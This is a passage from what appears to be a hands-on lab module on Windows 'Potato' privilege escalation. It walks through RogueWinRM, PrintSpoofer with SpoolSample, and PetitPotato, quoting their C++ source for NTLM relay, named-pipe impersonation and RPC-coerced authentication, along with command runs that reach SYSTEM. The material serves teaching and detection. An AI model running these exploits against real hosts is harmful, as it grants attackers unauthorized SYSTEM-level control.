	shutdown(ClientSocket, SD_SEND);
	WSACleanup();
```

NTLM Type 3 messages are finalized with a concluding `AcceptSecurityContext` call, which establishes a SYSTEM security context.

```cpp
int LocalNegotiator::handleType3(char* ntlmBytes, int len)
{
	//printf("\n--handleType3 start --\n");

	InitTokenContextBuffer(&secClientBufferDesc, &secClientBuffer);
	InitTokenContextBuffer(&secServerBufferDesc, &secServerBuffer);

	secClientBuffer.cbBuffer = static_cast<unsigned long>(len);
	secClientBuffer.pvBuffer = ntlmBytes;

	ULONG fContextAttr;
	TimeStamp tsContextExpiry;
	int status = AcceptSecurityContext(
		&hCred,
		phContext,
		&secClientBufferDesc,
		ASC_REQ_ALLOCATE_MEMORY | ASC_REQ_CONNECTION,
		//STANDARD_CONTEXT_ATTRIBUTES,
		SECURITY_NATIVE_DREP,
		phContext,
		&secServerBufferDesc,
		&fContextAttr,
		&tsContextExpiry);

	authResult = status;

	//printf("\n-- Result of AcceptSecurityContext() = status: 0x%x--\n", status);
	//printf("\n--handleType3 end --\n");
	return status;
}
```

Returning to `RunRogueWinRM`, after the listener is initialized, the code waits for the BITS service to stop and then triggers it using `triggerBits` at [line 116](https://github.com/antonioCoco/RogueWinRM/blob/3d5ad5c7826d00c19c83fa6c28e01b6b1d24d489/RogueWinRM.cpp#L116).

```cpp
do {
		bitsRunning = isBitsRunning();
		if (bitsRunning) 
			Sleep(30000);
	} while (bitsRunning);
	triggerBitsStatus = triggerBits();
```

The [`triggerBits`](https://github.com/antonioCoco/RogueWinRM/blob/3d5ad5c7826d00c19c83fa6c28e01b6b1d24d489/RogueWinRM.cpp#L671) function instantiates a BITS COM object, which starts the service and triggers SPNEGO authentication.

```cpp
bool triggerBits(void) {
	bool status=false;
	HRESULT result = -1;
	CLSID clsid;
	IUnknown* unknown1 = NULL;
	CoInitialize(nullptr);
	CLSIDFromString(OLESTR("{4991d34b-80a1-4291-83b6-3328366b9097}"), &clsid);
	result = CoCreateInstance(clsid, NULL, CLSCTX_LOCAL_SERVER, IID_IUnknown, (void**)&unknown1);
	if (result == S_OK) {
		status = true;
		unknown1->Release();
	}
	else {
		printf("CoCreateInstance failed with error 0x%x\n", result);
		status = false;
	}
	CoUninitialize();
	return status;
}
```

Once authentication completes, `RunRogueWinRM` calls `QuerySecurityContextToken` to retrieve the SYSTEM access token at [line 150](https://github.com/antonioCoco/RogueWinRM/blob/3d5ad5c7826d00c19c83fa6c28e01b6b1d24d489/RogueWinRM.cpp#L150).

```cpp
	if (negotiator->authResult != -1)
	{
		HANDLE hToken;
		TOKEN_PRIVILEGES tkp;
		SECURITY_DESCRIPTOR sdSecurityDescriptor;
		printf("\n[+] authresult %d\n", negotiator->authResult);

		fflush(stdout);

		// Get a token for this process. 
		if (!OpenProcessToken(GetCurrentProcess(),
			TOKEN_ALL_ACCESS, &hToken))return 0;

		//enable privileges
		EnablePriv(hToken, SE_IMPERSONATE_NAME);
		EnablePriv(hToken, SE_ASSIGNPRIMARYTOKEN_NAME);
		PTOKEN_TYPE ptg;
		DWORD dwl = 0;
		HANDLE hProcessToken;
		OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS,
			&hProcessToken);

		QuerySecurityContextToken(negotiator->phContext, &elevated_token);
		IsTokenSystem(elevated_token);

		GetTokenInformation(elevated_token, TokenType, &ptg, sizeof(TOKEN_TYPE), &dwl);
```

In summary, RogueWinRM operates as follows:

1. Instantiates a BITS COM object, which starts the service.
2. BITS authenticates using SPNEGO to enumerate WinRM listeners.
3. RogueWinRM intercepts the SPNEGO exchange and initiates NTLM negotiation.
4. [`AcceptSecurityContext`](https://learn.microsoft.com/en-us/windows/win32/api/sspi/nf-sspi-acceptsecuritycontext) returns an NTLM challenge.
5. RogueWinRM generates a `negTokenTarg` response.
6. BITS sends the NTLM authentication message.
7. RogueWinRM finalizes the negotiation and establishes a SYSTEM security context.
8. RogueWinRM extracts the resulting impersonation token.

![Diagram of NTLM relay: RogueWinRM (port 5985) communicates with BITS Service (CoCreateInstance, SPNEGO/NTLM negotiate → challenge → auth), relays the negotiate/challenge/auth to AcceptSecurityContext, resulting in SYSTEM impersonation.](images/module-334-100.png)<br>

---
## Testing

The `WinRM` service must not be running for the `RogueWinRM` technique to work. Therefore, first, we stop the `WinRM` service using the PowerShell `Stop-Service` command or `sc.exe`.

```powershell
PS C:\> Stop-Service winrm
```

Then, we can launch a `cmd.exe` process running in the context of the `NT AUTHORITY\LocalService` account using `PsExec64.exe`

```shell
C:\> C:\Users\Public\PSTools\PsExec64.exe -i -u "nt authority\local service" cmd.exe
```

We now have the `SeImpersonatePrivilege`, which allows us to simply execute `RogueWinRM.exe` as follows:


```shell
C:\Users\Public\Executables> whoami
nt authority\local service

C:\Users\Public\Executables> RogueWinRM.exe -p cmd.exe

Listening for connection on port 5985 ....

Received http negotiate request

Sending the 401 http response with ntlm type 2 challenge

Received http packet with ntlm type3 response

Using ntlm type3 response in AcceptSecurityContext()

BITS triggered!

[+] authresult 0
NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
```

This will result in the creation of a `cmd.exe` process running under the `NT AUTHORITY\SYSTEM` context.

```shell
Microsoft Windows [Version 10.0.26100.6584]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32> whoami
nt authority\system
```


# Abusing RPC & PrintSpoofer - T1134
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Please go back to the "<code>RoguePotato</code>" section and click on "<code>Click here to spawn the target system!</code>". Then establish an RDP session to the target IP using the provided credentials in order to follow along in the current section.</p>
    </div>
</div>

<u>Within the test virtual machine, the compiled sample binary and related tools can be found at the following locations:</u>

* **SpoolSample.exe**: `C:\Users\Public\Executables\SpoolSample.exe`
* **PrintSpoofer.exe**: `C:\Users\Public\Executables\PrintSpoofer.exe`
* **spoolsample.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\spoolsample.pcapng`
* **spoolsample_local.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\spoolsample_local.pcapng`
* **PrintSpoofer.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\PrintSpoofer.pcapng`

---
## Abusing RPC - T1134

While most classical Potato exploits rely on [`CoGetInstanceFromIStorage`](https://learn.microsoft.com/en-us/windows/win32/api/objbase/nf-objbase-cogetinstancefromistorage) to unmarshal a custom [`OBJREF`](https://en.wikipedia.org/wiki/OBJREF), other techniques can be used to coerce authentication from the `SYSTEM` account and relay it. One such technique is known as the [Printer Bug](https://fr.slideshare.net/slideshow/derbycon-the-unintended-risks-of-trusting-active-directory/118363679#47), originally implemented in the [SpoolSample](https://github.com/leechristensen/SpoolSample) tool. SpoolSample is described as a tool that coerces Windows hosts into authenticating to another machine via the [`MS-RPRN`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/d42db7d5-f141-4466-8f47-0a4be14e2fc1) RPC interface.

The `MS-RPRN` Print System Remote Protocol defines communication for print job control and print system management between a client and a server. [SpoolSample](https://github.com/leechristensen/SpoolSample) uses the [`RpcRemoteFindFirstPrinterChangeNotificationEx`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d) RPC call to create a remote change notification object that monitors printer changes and delivers notifications to a print client using [`RpcRouterReplyPrinter`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/38bf5d2c-e4a7-44b2-b16f-91ff8226f836) or [`RpcRouterReplyPrinterEx`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/1b44cb82-95b5-485c-9ec9-0360c3a3ecb0). This process results in authentication between the server and the client.

```text
DWORD RpcRemoteFindFirstPrinterChangeNotificationEx(
   [in] PRINTER_HANDLE hPrinter,
   [in] DWORD fdwFlags,
   [in] DWORD fdwOptions,
   [in, string, unique] wchar_t* pszLocalMachine,
   [in] DWORD dwPrinterLocal,
   [in, unique] RPC_V2_NOTIFY_OPTIONS* pOptions
);
```

Originally, SpoolSample was used to coerce domain controllers into authenticating to an attacker-controlled machine in order to facilitate unconstrained delegation attacks. However, the `RpcRemoteFindFirstPrinterChangeNotificationEx` call can also be used to trigger local authentication on the same host.

### PrintSpoofer

Let's begin by running SpoolSample and analyzing the resulting network traffic.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">In the following examples, we assume a workstation with the hostname <code>WS-1</code>. The PCAP files that capture the traffic generated by these commands can be analyzed with Wireshark.</p>
    </div>
</div>

```shell
C:\Users\Public\Executables>SpoolSample.exe dc01 WS-1
[+] Converted DLL to shellcode
[+] Executing RDI
[+] Calling exported function
TargetServer: \\dc01, CaptureServer: \\WS-1
Attempted printer notification and received an invalid handle. The coerced authentication probably worked!
```

DCERPC traffic analysis shows that immediately after the `RFFPCNEX` (`RemoteFindFirstPrinterChangeNotificationEx`) request, the computer `DC01` (`192.168.127.185`) performs NTLMSSP authentication to the target system `WS-1` (`192.168.127.132`) using the computer account `DC01$`. This activity flow can be observed in the capture file `spoolsample.pcapng`.

![Wireshark packet list showing DCERPC/SPOOLSS traffic over SMB (port 445) between 192.168.127.132 and 192.168.127.185; highlighted SPOOLSS call is RpcRemoteFindFirstPrinterChangeNotificationEx with NTLMSSP negotiate/challenge/auth (user CORP\DC01$).](images/module-334-101.png)<br>

This authentication occurs in the context of `SPOOLSS v1.0`, as the `MS-RPRN` protocol uses RPC over named pipes for client-server communication, specifically the well-known endpoint `\pipe\spoolss`. To execute SpoolSample locally, the `127.0.0.1` loopback address can be used as the capture server.

```shell
C:\Users\Public\Executables>SpoolSample.exe ws-1 127.0.0.1
[+] Converted DLL to shellcode
[+] Executing RDI
[+] Calling exported function
TargetServer: \\ws-1, CaptureServer: \\127.0.0.1
Attempted printer notification and received an invalid handle. The coerced authentication probably worked!
```

Inspection of the network traffic confirms local NTLMSSP authentication in the `SPOOLSS` context originating from the `WS-1` system. The following activity flow can be observed in the capture file `spoolsample_local.pcapng`.

![Wireshark screenshot showing loopback traffic (127.0.0.1→127.0.0.1) over SMB2/port 445 with DCERPC/SPOOLSS bind and OpenPrinter request/response; lower panes display packet details and hex including “NTLMSSP” and “WS-1CORP”.](images/module-334-103.png)<br>

Using **Process Monitor** with a filter on paths containing `spoolss`, executing SpoolSample locally reveals file operations on `\\127.0.0.1\pipe\spoolss` initiated by the Print Spooler service process `spoolsv.exe`.

![Process Monitor showing spoolsv.exe (PID 1868) repeatedly accessing \\127.0.0.1\pipe\spoolss (CreateFile/ReadFile/WriteFile) with all operations SUCCESS.](images/module-334-102.png)<br>

At this stage, SpoolSample can trigger authentication to the `\pipe\spoolss` named pipe, but it cannot be used for impersonation because the pipe is owned and managed by `SYSTEM`. Supplying an arbitrary named pipe path as the capture server fails validation.

```shell
C:\Users\Public\Executables>SpoolSample.exe ws-1 127.0.0.1\pipe\test
[+] Converted DLL to shellcode
[+] Executing RDI
[+] Calling exported function
TargetServer: \\ws-1, CaptureServer: \\127.0.0.1\pipe\test
Attempted printer notification and received an invalid handle. The coerced authentication probably worked!
```



However, by including `/` in the capture server string, the value passes validation and is later converted to `\` during named pipe path construction. For example, the path `127.0.0.1/pipe/test` is transformed into `\\127.0.0.1\pipe\test\pipe\spoolss` and used by the Print Spooler service.

```shell
C:\Users\Public\Executables>SpoolSample.exe 10.129.239.89 127.0.0.1/pipe/test
[+] Converted DLL to shellcode
[+] Executing RDI
[+] Calling exported function
TargetServer: \\10.129.239.89, CaptureServer: \\127.0.0.1/pipe/test
RpcRemoteFindFirstPrinterChangeNotificationEx failed.Error Code 1722 - The RPC server is unavailable.
```



Based on this behavior, the [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) tool (by [@itm4n](https://github.com/itm4n)) was developed.

```shell
C:\Users\Public\Executables>whoami
corp\kevin

C:\Users\Public\Executables>whoami /priv | findstr SeImpersonate
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled

C:\Users\Public\Executables>PrintSpoofer.exe -c cmd.exe
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[!] CreateProcessAsUser() failed because of a missing privilege, retrying with CreateProcessWithTokenW().
[+] CreateProcessWithTokenW() OK
```

The previous command triggers the creation of a new `cmd.exe` window in which we are logged in using the domain controller machine account.

```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
corp\dc01$
```



The primary logic of this tool resides in the [`DoMain`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L122) function. PrintSpoofer first checks for the presence of the `SE_IMPERSONATE_NAME` privilege and enables it. It then generates a UUID string using [`GenerateRandomPipeName`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L286), which is used as part of the named pipe identifier.

```cpp
DWORD DoMain()
{
	LPWSTR pwszPipeName = NULL;
	HANDLE hSpoolPipe = INVALID_HANDLE_VALUE;
	HANDLE hSpoolPipeEvent = INVALID_HANDLE_VALUE;
	HANDLE hSpoolTriggerThread = INVALID_HANDLE_VALUE;
	DWORD dwWait = 0;

	if (!CheckAndEnablePrivilege(NULL, SE_IMPERSONATE_NAME))
	{
		wprintf(L"[-] A privilege is missing: '%ws'\n", SE_IMPERSONATE_NAME);
		goto cleanup;
	}

	wprintf(L"[+] Found privilege: %ws\n", SE_IMPERSONATE_NAME);

	if (!GenerateRandomPipeName(&pwszPipeName))
	{
		wprintf(L"[-] Failed to generate a name for the pipe.\n");
		goto cleanup;
	}

// <SNIP>
```



PrintSpoofer then calls [`CreateSpoolNamedPipe`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L302) to construct the full named pipe path, initialize the security descriptor, and invoke `CreateNamedPipe` to create the pipe.

```cpp
HANDLE CreateSpoolNamedPipe(LPWSTR pwszPipeName)
{
	HANDLE hPipe = NULL;
	LPWSTR pwszPipeFullname = NULL;
	SECURITY_DESCRIPTOR sd = { 0 };
	SECURITY_ATTRIBUTES sa = { 0 };

	pwszPipeFullname = (LPWSTR)malloc(MAX_PATH * sizeof(WCHAR));
	if (!pwszPipeFullname)
		return NULL;

	StringCchPrintf(pwszPipeFullname, MAX_PATH, L"\\\\.\\pipe\\%ws\\pipe\\spoolss", pwszPipeName);

	if (!InitializeSecurityDescriptor(&sd, SECURITY_DESCRIPTOR_REVISION))
	{
		wprintf(L"InitializeSecurityDescriptor() failed. Error: %d\n", GetLastError());
		free(pwszPipeFullname);
		return NULL;
	}

	if (!ConvertStringSecurityDescriptorToSecurityDescriptor(L"D:(A;OICI;GA;;;WD)", SDDL_REVISION_1, &((&sa)->lpSecurityDescriptor), NULL))
	{
		wprintf(L"ConvertStringSecurityDescriptorToSecurityDescriptor() failed. Error: %d\n", GetLastError());
		free(pwszPipeFullname);
		return NULL;
	}

	// The FILE_FLAG_OVERLAPPED flag is what allows us to create an async pipe.
	hPipe = CreateNamedPipe(pwszPipeFullname, PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED, PIPE_TYPE_BYTE | PIPE_WAIT, 10, 2048, 2048, 0, &sa);
	if (hPipe == INVALID_HANDLE_VALUE)
	{
		wprintf(L"CreateNamedPipe() failed. Error: %d\n", GetLastError());
		free(pwszPipeFullname);
		return NULL;
	}
// 
```



After the named pipe is created, PrintSpoofer connects to it using [`ConnectSpoolNamedPipe`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L343).

```cpp
HANDLE ConnectSpoolNamedPipe(HANDLE hPipe)
{
	HANDLE hPipeEvent = INVALID_HANDLE_VALUE;
	OVERLAPPED ol = { 0 };

	// Create a non-signaled event for the OVERLLAPED structure
	hPipeEvent = CreateEvent(NULL, TRUE, FALSE, NULL);
	if (!hPipeEvent)
	{
		wprintf(L"CreateEvent() failed. Error: %d\n", GetLastError());
		return NULL;
	}

	ZeroMemory(&ol, sizeof(OVERLAPPED));
	ol.hEvent = hPipeEvent;

	// Connect the pipe asynchronously
	if (!ConnectNamedPipe(hPipe, &ol))
	{
		if (GetLastError() != ERROR_IO_PENDING)
		{
			wprintf(L"ConnectNamedPipe() failed. Error: %d\n", GetLastError());
			return NULL;
		}
	}

	return hPipeEvent;
}
```



PrintSpoofer then invokes [`TriggerNamedPipeConnection`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L372), which starts [`TriggerNamedPipeConnectionThread`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L384) in a new thread.

```cpp
HANDLE TriggerNamedPipeConnection(LPWSTR pwszPipeName)
{
	HANDLE hThread = NULL;
	DWORD dwThreadId = 0;

	hThread = CreateThread(NULL, 0, TriggerNamedPipeConnectionThread, pwszPipeName, 0, &dwThreadId);
	if (!hThread)
		wprintf(L"CreateThread() failed. Error: %d\n", GetLastError());

	return hThread;
}
```



`TriggerNamedPipeConnectionThread` sends the [`RpcRemoteFindFirstPrinterChangeNotificationEx`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d) RPC request, forcing the Print Spooler service to connect and authenticate to the controlled named pipe.

```cpp
DWORD WINAPI TriggerNamedPipeConnectionThread(LPVOID lpParam)
{
	
    // <SNIP>

	if (!GetComputerName(pwszComputerName, &dwComputerNameLen))
		goto cleanup;

	pwszTargetServer = (LPWSTR)malloc(MAX_PATH * sizeof(WCHAR));
	if (!pwszTargetServer)
		goto cleanup;

	pwszCaptureServer = (LPWSTR)malloc(MAX_PATH * sizeof(WCHAR));
	if (!pwszCaptureServer)
		goto cleanup;

	StringCchPrintf(pwszTargetServer, MAX_PATH, L"\\\\%ws", pwszComputerName);
	StringCchPrintf(pwszCaptureServer, MAX_PATH, L"\\\\%ws/pipe/%ws", pwszComputerName, pwszPipeName);

	RpcTryExcept
	{
		if (RpcOpenPrinter(pwszTargetServer, &hPrinter, NULL, &devmodeContainer, 0) == RPC_S_OK)
		{
			RpcRemoteFindFirstPrinterChangeNotificationEx(hPrinter, PRINTER_CHANGE_ADD_JOB, 0, pwszCaptureServer, 0, NULL);
			RpcClosePrinter(&hPrinter);
		}
	}
	RpcExcept(EXCEPTION_EXECUTE_HANDLER);
	{
		// Expect RPC_S_SERVER_UNAVAILABLE
	}
	RpcEndExcept;

    // <SNIP>
```



Once authentication is triggered, PrintSpoofer executes [`GetSystem`](https://github.com/itm4n/PrintSpoofer/blob/master/PrintSpoofer/PrintSpoofer.cpp#L443). This function impersonates the named pipe client using [`ImpersonateNamedPipeClient`](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient), duplicates the resulting access token, and executes the payload using [`CreateProcessAsUserA`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasusera) or [`CreateProcessWithTokenW`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw).

```cpp
BOOL GetSystem(HANDLE hPipe)
{
	BOOL bResult = FALSE;
	HANDLE hSystemToken = INVALID_HANDLE_VALUE;
	HANDLE hSystemTokenDup = INVALID_HANDLE_VALUE;

	DWORD dwCreationFlags = 0;
	LPWSTR pwszCurrentDirectory = NULL;
	LPVOID lpEnvironment = NULL;
	PROCESS_INFORMATION pi = { 0 };
	STARTUPINFO si = { 0 };

	if (!ImpersonateNamedPipeClient(hPipe)) 
	{
		wprintf(L"ImpersonateNamedPipeClient(). Error: %d\n", GetLastError());
		goto cleanup;
	}

	if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hSystemToken))
	{
		wprintf(L"OpenThreadToken(). Error: %d\n", GetLastError());
		goto cleanup;
	}

	if (!DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hSystemTokenDup))
	{
		wprintf(L"DuplicateTokenEx() failed. Error: %d\n", GetLastError());
		goto cleanup;
	}

	if (g_dwSessionId)
	{
		if (!SetTokenInformation(hSystemTokenDup, TokenSessionId, &g_dwSessionId, sizeof(DWORD)))
		{
			wprintf(L"SetTokenInformation() failed. Error: %d\n", GetLastError());
			goto cleanup;
		}
	}

    // <SNIP>
```



### Summary
To sum up, the [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) tool operates as follows:

1. Generates a random UUID and appends it to `\pipe\spoolsv` to create a named pipe using `CreateNamedPipe`, then connects to it using `ConnectSpoolNamedPipe`.
2. Issues a local `RpcRemoteFindFirstPrinterChangeNotificationEx` RPC call to force the Print Spooler service `spoolsv.exe` to connect to the named pipe.
3. The Print Spooler service connects and authenticates to the attacker-controlled named pipe.
4. Impersonates the Print Spooler service using `ImpersonateNamedPipeClient`.
5. Duplicates the access token and executes the target command using `CreateProcessAsUser` or `CreateProcessWithTokenW`.

The following diagram shows this operating mode in detail:

![Diagram of PrintSpoofer abuse flow: (1) PrintSpoofer creates a named pipe \\.\pipe\<pipe name>\pipe\spoolss; (2) calls RpcRemoteFindFirstPrinterChangeNotificationEx (ALPC) to spoolss; (3) spoolss connects to the pipe; (4) ImpersonateNamedPipeClient; (5) results in SYSTEM impersonation.](images/module-334-104.png)<br>


# PetitPotato

---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, establish an RDP session to the target IP using the provided credentials. Most of the actions and commands covered from this point to the end of this section can be replicated on the target system, providing a more comprehensive understanding of the presented topics.</p>
    </div>
</div>

<u>Within the test VM, the compiled sample program and related tools can be found at the following paths:</u>

* **PetitPotato.exe**: `C:\Users\Public\Executables\PetitPotato.exe`
* **PsExec64.exe**: ` C:\Users\Public\PSTools\PsExec64.exe`

---

Besides MS-RPRN, other protocols can be abused to coerce Windows hosts into authenticating to other machines. For example, the [Encrypting File System Remote (EFSRPC) Protocol](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-efsr/08796ba8-01c8-4872-9221-1000ec2eff31) performs maintenance and management operations on encrypted data stored remotely and accessed over a network. This vulnerability was originally discovered by the [Google Project Zero team](https://project-zero.issues.chromium.org/issues/42451340). Some functions, such as `EfsRpcOpenFileRaw`, which opens an encrypted object on the server for backup or restore, incorrectly implement security checks for the file path. This allows an attacker to pass a UNC path in the form `\\10.0.0.2\fake_share\fake_file` and force the server to authenticate to the destination to access the share.

```text
long EfsRpcOpenFileRaw(
   [in] handle_t binding_h,
   [out] PEXIMPORT_CONTEXT_HANDLE* hContext,
   [in, string] wchar_t* FileName,
   [in] long Flags
 );
```

Later, a proof-of-concept tool was developed and named [`PetitPotam`](https://github.com/topotam/PetitPotam/tree/main). PetitPotam supports seven different API calls to trigger authentication, where `EfsRpcOpenFileRaw` was partially fixed with [CVE-2021-36942](https://nvd.nist.gov/vuln/detail/cve-2021-36942).

Based on PetitPotam, a local version called [PetitPotato](https://github.com/wh0amitz/PetitPotato/tree/master) (by @wh0amitz) was developed.

**PetitPotato** main code is implemented in the function [`wmain`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L463). Initially, PetitPotato creates a new thread to run the named pipe server using [`LaunchNamedPipeServer`](https://github.com/wh0amitz/PetitPotato/blob/047aebdc7a05fab2c08eff2bbac984f59fc218cf/PetitPotato/PetitPotato.cpp#L128). It then creates an RPC binding and executes `EfsRpcTrigger` to trigger authentication. First, we can spawn a `cmd.exe` process running under the `nt authority\local service` account, which grants `SeImpersonatePrivilege`.

```shell
C:\> C:\Users\Administrator\Desktop\PSTools\PsExec64.exe -i -u "nt authority\local service" cmd.exe

C:\> whoami
nt authority\local service
```

We can then run `PetitPotato.exe` with option `0` to trigger the creation of a `cmd.exe` process that runs in the `NT AUTHORITY\SYSTEM` security context.

```shell
C:\Users\Public\Executables>PetitPotato.exe 0 cmd.exe

[+] Malicious named pipe running on \\.\pipe\petit\pipe\srvsvc.
[+] Invoking EfsRpcOpenFileRaw with target path: \\localhost/pipe/petit\C$\wh0nqs.txt.
[+] The connection is successful.
[+] ImpersonateNamedPipeClient OK.
[+] OpenThreadToken OK.
[+] DuplicateTokenEx OK.
[+] CreateProcessAsUser OK.
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system
```

PetitPotato uses [`CreateRpcBinding`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L167) to establish a client-side binding handle to the `\\pipe\\efsrpc` endpoint for RPC communication at [line 494](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L494) of `wmain`:

```cpp
void wmain(int argc, wchar_t* argv[])
{
  // <SNIP>

    hThread = CreateThread(NULL, 0, LaunchNamedPipeServer, (LPWSTR)argv[2], 0, NULL);
    DWORD efsId = (DWORD)_wtol(argv[1]);

    Sleep(1000);

    if (!CreateRpcBinding(&hBinding))
    {
        printf("[-] Create rpc binding failed: %i\n");
        return;
    }

    EfsRpcTrigger(hBinding, efsId);

  // <SNIP>
```



The [`EfsRpcTrigger`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L247) function invokes the corresponding RPC call using the previously configured RPC binding and the file path `\\\\localhost/pipe/petit\\C$\\wh0nqs.txt`. As a result, the EfsRpc service performs authentication to the destination named pipe to access the file share.

```cpp
BOOL CreateRpcBinding(RPC_BINDING_HANDLE* hBinding)
{
    BOOL status = FALSE;
    RPC_WSTR ObjUuid = (RPC_WSTR)L"df1941c5-fe89-4e79-bf10-463657acf44d";                // Pointer to a null-terminated string representation of an object UUID.
    RPC_WSTR ProtSeq = (RPC_WSTR)L"ncacn_np";                                            // Pointer to a null-terminated string representation of a protocol sequence.;
    RPC_WSTR NetworkAddr = (RPC_WSTR)L"\\\\127.0.0.1";                                   // Pointer to a null-terminated string representation of a network address.
    RPC_WSTR Endpoint = NULL;                                                            // Pointer to a null-terminated string representation of an endpoint.
    RPC_WSTR Options = NULL;                                                             // Pointer to a null-terminated string representation of network options.
    RPC_WSTR StringBinding;                                                              // Returns a pointer to a pointer to a null-terminated string representation of a binding handle.

    RPC_STATUS RpcStatus;

    *hBinding = NULL;

    RpcStatus = RpcStringBindingComposeW(ObjUuid, ProtSeq, NetworkAddr, Endpoint, Options, &StringBinding);
    if (RpcStatus != RPC_S_OK) {
        printf("[-] RpcStringBindingComposeW() Error: %i\n", GetLastError());
        return status;
    }


    RpcStatus = RpcBindingFromStringBindingW(
        StringBinding,    // Previously created string binding
        hBinding    // Output binding handle
    );
    if (RpcStatus != RPC_S_OK) {
        printf("[-] RpcBindingFromStringBindingW() Error: %i\n", GetLastError());
        return status;
    }

    // PetitPotam bypass via RPC_C_AUTHN_LEVEL_PKT_PRIVACY: https://github.com/zcgonvh/EfsPotato/pull/5
    RpcStatus = RpcBindingSetAuthInfoW(*hBinding, NetworkAddr, RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_AUTHN_GSS_NEGOTIATE, 0, RPC_C_AUTHZ_NONE);
    if (RpcStatus != RPC_S_OK) {
        printf("[-] RpcBindingSetAuthInfoW() Error: %i\n", GetLastError());
        return status;
    }

    // <SNIP>
```


PetitPotato uses [`LaunchNamedPipeServer`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L128) to create the named pipe `\\\\.\\pipe\\petit\\pipe\\srvsvc` (which can be monitored for **detection purposes**) and waits for a client connection using [`ConnectNamedPipe`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L150).



Once a client successfully connects to the named pipe, `LaunchNamedPipeServer` executes the [`GetSystem`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L160) function. Similar to PrintSpoofer, PetitPotato uses `GetSystem` to impersonate the named pipe client with [`ImpersonateNamedPipeClient`](https://github.com/wh0amitz/PetitPotato/blob/master/PetitPotato/PetitPotato.cpp#L34). `ImpersonateNamedPipeClient` duplicates the access token, and executes the payload command using `CreateProcessAsUser` or `CreateProcessWithTokenW`.

```cpp
DWORD WINAPI LaunchNamedPipeServer(LPVOID lpParam)
{
    HANDLE hNamedPipe = NULL;
    LPWSTR lpName;
    LPWSTR lpCommandLine = (LPWSTR)lpParam;

    SECURITY_DESCRIPTOR sd = { 0 };
    SECURITY_ATTRIBUTES sa = { 0 };

    lpName = (LPWSTR)LocalAlloc(LPTR, MAX_PATH * sizeof(WCHAR));
    StringCchPrintfW(lpName, MAX_PATH, L"\\\\.\\pipe\\petit\\pipe\\srvsvc");

    if ((hNamedPipe = CreateNamedPipe(lpName, PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED, PIPE_TYPE_BYTE | PIPE_WAIT, 10, 2048, 2048, 0, &sa)))
    {
        printf("\n[+] Malicious named pipe running on %S.\n", lpName);
    }
    else
    {
        printf("[-] ImpersonateNamedPipeClient() Error: %i.\n", GetLastError());
        return 0;
    }

    if (ConnectNamedPipe(hNamedPipe, NULL) != NULL)
    {
        printf("[+] The connection is successful.\n");
    }
    else
    {
        printf("[-] ConnectNamedPipe() Error: %i.\n", GetLastError());
        return 0;
    }

    GetSystem(hNamedPipe, lpCommandLine);
    CloseHandle(hNamedPipe);

    return 0;
}
```

### Summary

1. PetitPotato creates the named pipe `\\\\.\\pipe\\petit\\pipe\\srvsvc` using `CreateNamedPipe`. After creation, it connects to the pipe with `ConnectNamedPipe` and waits for a client connection.
